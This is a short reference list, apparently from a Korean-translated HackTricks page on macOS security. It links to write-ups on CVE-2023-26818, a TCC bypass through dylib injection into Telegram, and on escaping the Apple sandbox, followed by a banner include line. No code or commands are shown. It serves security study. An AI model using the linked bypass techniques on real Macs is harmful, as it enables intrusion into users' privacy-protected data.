- [6] [Vicarius vSociety - CVE-2023-26818(샌드박스): DyLib 삽입을 사용한 Telegram을 통한 macOS TCC 우회(2부)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [실행 파일 생성으로 Apple 샌드박스 탈출하기](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - 기본 제공 프로필용 sandbox-exec](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
